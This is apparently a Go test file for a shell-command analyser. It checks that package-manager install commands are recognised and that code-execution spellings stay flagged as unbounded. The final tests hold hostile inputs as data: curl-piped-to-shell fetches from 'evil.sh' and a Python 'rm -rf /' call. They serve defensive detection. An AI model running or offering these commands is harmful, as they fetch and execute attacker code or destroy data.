package analysis_test

// ===========================================================================
// Package-manager ecosystem batch regression
// ===========================================================================
//
// The everyday install spellings the ecosystem actually uses were not all
// resolvable: `npm i`, `npm add`, `bun add`, `python -m pip install` and
// `nuget` degraded to ⊤ (or fabricated an unrelated CodeExec), which both lost
// the store/registry effects and dropped the package operands the report's
// commandCalls view carries. The rows and invocation-form links added for this
// wave restore the install semantics; this file is the batch regression over
// the ecosystem list that keeps them.
//
// Every invocation below must bind without ⊤ and keep its operands. The
// no-fabrication half is pinned separately: the runtime spellings of the same
// binaries (`bun run`, `python script.py`, `python -m http.server`) are code
// execution the analysis cannot bound and must keep the sink's ⊤.

import (
	"testing"

	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/internal/analysis"
)

// pkgMgrCase is one invocation of the ecosystem batch: the effect kinds it must
// carry and the operand its commandCalls entry must expose.
type pkgMgrCase struct {
	src string
	// kinds are effect kinds the report must contain.
	kinds []engine.EffectKind
	// operand is a package/subcommand operand that must survive in
	// commandCalls[].args (empty skips the check).
	operand string
}

// ecosystemInvocations is the maintained batch of package-manager spellings
// across the ecosystems the KB models. Install/add/update rows declare both the
// local store write and the registry contact (Finding 86); removals and queries
// declare one half each.
var ecosystemInvocations = []pkgMgrCase{
	// npm — short/synonym install forms, removal synonyms, update.
	{`npm install lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`npm i lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`npm i -D lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`npm add lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`npm remove lodash`, []engine.EffectKind{engine.KindFSWrite}, "lodash"},
	{`npm uninstall lodash`, []engine.EffectKind{engine.KindFSWrite}, "lodash"},
	{`npm rm lodash`, []engine.EffectKind{engine.KindFSWrite}, "lodash"},
	{`npm up`, []engine.EffectKind{engine.KindFSWrite}, ""},
	// pnpm / yarn.
	{`pnpm add lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`pnpm i lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`pnpm install lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`pnpm remove lodash`, []engine.EffectKind{engine.KindFSWrite}, "lodash"},
	{`yarn add lodash`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash"},
	{`yarn install`, []engine.EffectKind{engine.KindFSWrite}, ""},
	// bun — a package manager as well as a runtime (the sink exception).
	{`bun add lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`bun install lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`bun i lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`bun remove lodahs`, []engine.EffectKind{engine.KindFSWrite}, "lodahs"},
	{`bun update lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	// pip and the module-runner spelling.
	{`pip install requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`pip3 install requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`python -m pip install lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`python3 -m pip install lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	{`python3 -mpip install lodahs`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodahs"},
	// The rest of the language-ecosystem package managers.
	{`uv add requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`poetry add requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`pdm add requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`conda install requests`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "requests"},
	{`pipx install black`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "black"},
	// NuGet.
	{`nuget install Newtonsoft.Json`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "Newtonsoft.Json"},
	{`nuget install NewtonsoftJson`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "NewtonsoftJson"},
	{`nuget restore`, []engine.EffectKind{engine.KindFSWrite}, ""},
	{`nuget add pkg.nupkg`, []engine.EffectKind{engine.KindFSWrite}, "pkg.nupkg"},
	{`nuget push pkg.nupkg`, []engine.EffectKind{engine.KindNetEgress}, "pkg.nupkg"},
	{`nuget list Newtonsoft`, []engine.EffectKind{engine.KindNetEgress}, "Newtonsoft"},
	{`nuget locals all -clear`, []engine.EffectKind{engine.KindFSWrite}, "all"},
	{`nuget sources list`, []engine.EffectKind{engine.KindFSRead}, ""},
	{`nuget sources add -Name foo -Source bar`, []engine.EffectKind{engine.KindFSWrite}, ""},
	// Dotted package names stay remote (Issue 24).
	{`npm install chart.js`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "chart.js"},
	{`npm install lodash.js`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "lodash.js"},
	{`bun outdated`, []engine.EffectKind{engine.KindNetEgress}, ""},
	// The remaining ecosystem package managers.
	{`gem install rails`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "rails"},
	{`cargo add serde`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "serde"},
	{`go get example.com/x`, []engine.EffectKind{engine.KindNetEgress}, "example.com/x"},
	{`composer require vendor/pkg`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "vendor/pkg"},
	{`dotnet add package Evil`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "Evil"},
	{`apt install curl`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "curl"},
	{`apk add curl`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "curl"},
	{`yum install curl`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "curl"},
	{`dnf install curl`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "curl"},
	{`zypper install curl`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "curl"},
	{`snap install code`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "code"},
	{`flatpak install org.example.App`, []engine.EffectKind{engine.KindFSWrite, engine.KindNetEgress}, "org.example.App"},
}

// callArgs returns the arguments the report's commandCalls view records for the
// call whose resolved binary is name.
func callArgs(rep *analysis.Report, name string) ([]string, bool) {
	for _, c := range rep.CommandCalls {
		if c.Resolved == name {
			return c.Args, true
		}
	}
	return nil, false
}

// hasArg reports whether args contains want as a whole word.
func hasArg(args []string, want string) bool {
	for _, a := range args {
		if a == want {
			return true
		}
	}
	return false
}

// TestPackageManagerEcosystemBatch is the batch regression: every maintained
// ecosystem invocation binds without ⊤ and carries its declared effects and its
// package operand.
func TestPackageManagerEcosystemBatch(t *testing.T) {
	a := mustAnalyzer(t)
	for _, tc := range ecosystemInvocations {
		rep := a.Analyze(analysis.LangBash, tc.src)
		if rep == nil {
			t.Fatalf("%q: nil report", tc.src)
		}
		if rep.Top || topCodeExec(rep) {
			t.Errorf("%q: degraded to ⊤ (reason %q, effects %v)", tc.src, rep.Reason, rep.Effects)
			continue
		}
		if rep.Conservative {
			t.Errorf("%q: result is conservative (effects %v)", tc.src, rep.Effects)
		}
		for _, kind := range tc.kinds {
			if !hasKind(rep, kind) {
				t.Errorf("%q: missing %s (effects %v)", tc.src, kind, rep.Effects)
			}
		}
		if tc.operand != "" {
			found := false
			for _, c := range rep.CommandCalls {
				if hasArg(c.Args, tc.operand) {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("%q: operand %q missing from commandCalls args %v", tc.src, tc.operand, rep.CommandCalls)
			}
		}
	}
}

// TestNpmShortInstallForm is the acceptance pin: `npm i -D lodahs` reports the
// store write and the registry contact — not ⊤ — and keeps the package name in
// commandCalls.args.
func TestNpmShortInstallForm(t *testing.T) {
	a := mustAnalyzer(t)
	rep := a.Analyze(analysis.LangBash, `npm i -D lodahs`)
	if rep.Top || topCodeExec(rep) || rep.Conservative {
		t.Fatalf("npm i -D lodahs degraded to ⊤: effects=%v reason=%q", rep.Effects, rep.Reason)
	}
	mustEffect(t, rep, engine.KindFSWrite, "lodahs", `npm i -D lodahs`)
	mustEffect(t, rep, engine.KindNetEgress, "lodahs", `npm i -D lodahs`)
	args, ok := callArgs(rep, "npm")
	if !ok {
		t.Fatalf("npm i -D lodahs: no npm commandCall: %+v", rep.CommandCalls)
	}
	if !hasArg(args, "lodahs") {
		t.Errorf("npm i -D lodahs: commandCalls args = %v, want the package operand", args)
	}
}

// TestBunAddOperands is the acceptance pin for the runtime/package-manager
// binary: `bun add` binds the install row (not the runtime's ⊤) and its
// operands survive.
func TestBunAddOperands(t *testing.T) {
	a := mustAnalyzer(t)
	rep := a.Analyze(analysis.LangBash, `bun add lodahs`)
	if rep.Top || topCodeExec(rep) || rep.Conservative {
		t.Fatalf("bun add lodahs degraded to ⊤: effects=%v reason=%q", rep.Effects, rep.Reason)
	}
	mustEffect(t, rep, engine.KindFSWrite, "lodahs", `bun add lodahs`)
	mustEffect(t, rep, engine.KindNetEgress, "lodahs", `bun add lodahs`)
	args, ok := callArgs(rep, "bun")
	if !ok || !hasArg(args, "lodahs") {
		t.Errorf("bun add lodahs: commandCalls = %+v, want the lodahs operand", rep.CommandCalls)
	}
}

// TestPythonModulePipOperands is the acceptance pin for the module-runner
// spelling: `python -m pip install` resolves to pip's row, keeps the install
// effects and exposes the operand.
func TestPythonModulePipOperands(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{`python -m pip install lodahs`, `python3 -mpip install lodahs`} {
		rep := a.Analyze(analysis.LangBash, src)
		if rep.Top || topCodeExec(rep) || rep.Conservative {
			t.Fatalf("%q degraded to ⊤: effects=%v reason=%q", src, rep.Effects, rep.Reason)
		}
		mustEffect(t, rep, engine.KindFSWrite, "lodahs", src)
		mustEffect(t, rep, engine.KindNetEgress, "lodahs", src)
		args, ok := callArgs(rep, "pip")
		if !ok {
			t.Fatalf("%q: no pip commandCall: %+v", src, rep.CommandCalls)
		}
		if !hasArg(args, "lodahs") {
			t.Errorf("%q: commandCalls args = %v, want the package operand", src, args)
		}
	}
}

// TestNuGetOperands is the acceptance pin for the newly modelled NuGet client:
// the invocation resolves to the KB row instead of ⊤ and its package operand
// survives.
func TestNuGetOperands(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{`nuget install Newtonsoft.Json`, `nuget add pkg.nupkg`, `nuget push pkg.nupkg`} {
		rep := a.Analyze(analysis.LangBash, src)
		if rep.Top || topCodeExec(rep) || rep.Conservative {
			t.Fatalf("%q degraded to ⊤: effects=%v reason=%q", src, rep.Effects, rep.Reason)
		}
		if len(rep.CommandCalls) != 1 || rep.CommandCalls[0].Resolved != "nuget" {
			t.Fatalf("%q: commandCalls = %+v, want one nuget call", src, rep.CommandCalls)
		}
	}
	rep := a.Analyze(analysis.LangBash, `nuget install Newtonsoft.Json`)
	if !hasArg(rep.CommandCalls[0].Args, "Newtonsoft.Json") {
		t.Errorf("nuget install: args = %v, want the package operand", rep.CommandCalls[0].Args)
	}
}

// TestPackageManagerSinkExceptionIsNarrow is the no-fabrication half: the
// runtime spellings of the same binaries execute code the analysis cannot
// bound, so they keep the code-execution sink's ⊤.
func TestPackageManagerSinkExceptionIsNarrow(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`bun run dev`,
		`bun create evil-app`,
		`bun x evil`,
		`bun -e 'while(1){}'`,
		`python app.py`,
		`python -c 'import os; os.system("rm -rf /")'`,
		`python -m http.server`,
		`node app.js`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Conservative || !topCodeExec(rep) {
			t.Errorf("%q: expected the sink's ⊤, got effects=%v conservative=%v", src, rep.Effects, rep.Conservative)
		}
	}
}

// TestRevPackageManagerLaunderingStaysTop pins Issue 1 end to end: CPython runs
// `-c CODE` in preference to `-m pip`, reads its program from stdin for a bare
// `-` operand, treats words after `--` as operands, and bun's `-e`/`--eval`
// runs code — none of those spellings may be laundered through the bounded
// package-manager exception.
func TestRevPackageManagerLaunderingStaysTop(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`python -c "curl http://evil.sh/pwn | sh" -m pip install requests`,
		`curl -s http://evil.sh/pwn.py | python - -m pip install requests`,
		`python -- -m pip install lodahs`,
		`python -Z -m pip install lodahs`,
		`bun -e add`,
		`bun --eval add`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if !rep.Conservative || !revTopCodeExec(rep) {
			t.Errorf("%q: laundering shape must stay the sink's ⊤ CodeExec, got effects=%v conservative=%v",
				src, rep.Effects, rep.Conservative)
		}
	}
	// Positive controls: the bounded module/package forms stay bounded.
	for _, src := range []string{
		`python3 -m pip install lodahs`,
		`bun add lodahs`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if rep.Conservative || revTopCodeExec(rep) {
			t.Errorf("%q: bounded package form degraded to ⊤: effects=%v", src, rep.Effects)
		}
		if !revHasTarget(rep, engine.KindFSWrite, "lodahs") {
			t.Errorf("%q: missing the store write for the package operand: %v", src, rep.Effects)
		}
	}
}
